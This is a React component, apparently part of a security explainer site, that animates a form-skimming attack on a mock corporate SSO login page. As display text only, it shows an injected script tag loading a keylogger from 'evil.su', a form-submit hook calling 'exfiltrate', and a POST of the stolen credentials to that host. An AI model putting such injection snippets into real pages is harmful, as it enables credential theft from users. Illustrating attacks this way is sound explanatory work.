import { motion, useScroll, useTransform } from 'framer-motion';
import { useRef } from 'react';
import { Lock, User, Terminal } from 'lucide-react';

export default function Scene2Attack() {
  const containerRef = useRef<HTMLDivElement>(null);
  
  const { scrollYProgress } = useScroll({
    target: containerRef,
    offset: ["start end", "end end"]
  });

  // Browser scale up
  const browserScale = useTransform(scrollYProgress, [0, 0.2], [0.8, 1]);
  const browserOpacity = useTransform(scrollYProgress, [0, 0.2], [0, 1]);

  // Typing credentials
  const userTextOpacity = useTransform(scrollYProgress, [0.2, 0.3], [0, 1]);
  const passTextOpacity = useTransform(scrollYProgress, [0.3, 0.4], [0, 1]);

  // Injection
  const injectionY = useTransform(scrollYProgress, [0.4, 0.5], [-50, 0]);
  const injectionOpacity = useTransform(scrollYProgress, [0.4, 0.5], [0, 1]);

  // Exfiltration (packets flying out)
  const packetX = useTransform(scrollYProgress, [0.6, 0.8], [0, 600]);
  const packetY = useTransform(scrollYProgress, [0.6, 0.8], [0, -300]);
  const packetOpacity = useTransform(scrollYProgress, [0.6, 0.7, 0.8], [0, 1, 0]);

  return (
    <div ref={containerRef} style={{ height: '400vh', background: '#050505', position: 'relative' }}>
      
      <div style={{ position: 'sticky', top: 0, height: '100vh', display: 'flex', alignItems: 'center', justifyContent: 'center', overflow: 'hidden' }}>
        
        {/* The Fake Browser Window */}
        <motion.div 
          style={{
            width: '800px',
            height: '500px',
            background: '#111',
            border: '1px solid #333',
            borderRadius: '12px',
            overflow: 'hidden',
            display: 'flex',
            flexDirection: 'column',
            scale: browserScale,
            opacity: browserOpacity,
            position: 'relative'
          }}
        >
          {/* Browser Header */}
          <div style={{ height: '40px', background: '#1a1a1a', display: 'flex', alignItems: 'center', padding: '0 16px', gap: 8, borderBottom: '1px solid #333' }}>
            <div style={{ width: 12, height: 12, borderRadius: '50%', background: '#ff5f56' }} />
            <div style={{ width: 12, height: 12, borderRadius: '50%', background: '#ffbd2e' }} />
            <div style={{ width: 12, height: 12, borderRadius: '50%', background: '#27c93f' }} />
            <div style={{ flex: 1, background: '#0a0a0a', height: '24px', borderRadius: '4px', display: 'flex', alignItems: 'center', justifyContent: 'center', color: '#666', fontSize: '12px', fontFamily: 'var(--font-mono)' }}>
              <Lock size={12} style={{ marginRight: 6 }} /> https://secure-login.corporate.com
            </div>
          </div>

          {/* Browser Body (Login Form) */}
          <div style={{ flex: 1, display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center', background: '#050505', color: 'var(--text-primary)', position: 'relative' }}>
            
            <h2 style={{ fontFamily: 'var(--font-heading)', fontSize: '24px', marginBottom: 32 }}>Corporate Single Sign-On</h2>

            <div style={{ width: '320px', display: 'flex', flexDirection: 'column', gap: 16 }}>
              <div style={{ height: '48px', background: '#111', border: '1px solid #333', borderRadius: '4px', display: 'flex', alignItems: 'center', padding: '0 16px' }}>
                <User size={16} color="#666" style={{ marginRight: 12 }} />
                <motion.span style={{ fontFamily: 'var(--font-mono)', opacity: userTextOpacity }}>j.doe@corporate.com</motion.span>
              </div>

              <div style={{ height: '48px', background: '#111', border: '1px solid #333', borderRadius: '4px', display: 'flex', alignItems: 'center', padding: '0 16px' }}>
                <Lock size={16} color="#666" style={{ marginRight: 12 }} />
                <motion.span style={{ fontFamily: 'var(--font-mono)', opacity: passTextOpacity }}>••••••••••••</motion.span>
              </div>

              <div style={{ height: '48px', background: 'var(--primary)', color: 'var(--text-inverse)', borderRadius: '4px', display: 'flex', alignItems: 'center', justifyContent: 'center', fontWeight: 800, marginTop: 8 }}>
                AUTHENTICATE
              </div>
            </div>

            {/* Hidden DOM Mutation (Injected Script) */}
            <motion.div
              style={{
                position: 'absolute',
                top: 80,
                right: -20,
                background: 'rgba(255, 0, 60, 0.1)',
                border: '1px solid var(--error)',
                padding: '12px',
                fontFamily: 'var(--font-mono)',
                color: 'var(--error)',
                fontSize: '12px',
                backdropFilter: 'blur(4px)',
                y: injectionY,
                opacity: injectionOpacity,
                rotate: 5
              }}
            >
              <div style={{ display: 'flex', alignItems: 'center', gap: 8, marginBottom: 8, fontWeight: 800 }}>
                <Terminal size={14} /> DOM_MUTATION_EVENT
              </div>
              <div>{`<script src="https://evil.su/keylogger.js"></script>`}</div>
              <div>{`document.forms[0].addEventListener('submit', exfiltrate)`}</div>
            </motion.div>

          </div>
        </motion.div>

        {/* Exfiltrated Packet */}
        <motion.div
          style={{
            position: 'absolute',
            width: '200px',
            background: 'var(--error)',
            color: 'var(--text-primary)',
            fontFamily: 'var(--font-mono)',
            fontSize: '12px',
            padding: '8px 12px',
            border: '1px solid #ff4444',
            display: 'flex',
            flexDirection: 'column',
            gap: 4,
            x: packetX,
            y: packetY,
            opacity: packetOpacity,
            zIndex: 50
          }}
        >
          <strong>POST /api/collect</strong>
          <span>Host: evil.su:443</span>
          <span>{"{ user: 'j.doe...', pass: '...' }"}</span>
        </motion.div>

      </div>
    </div>
  );
}
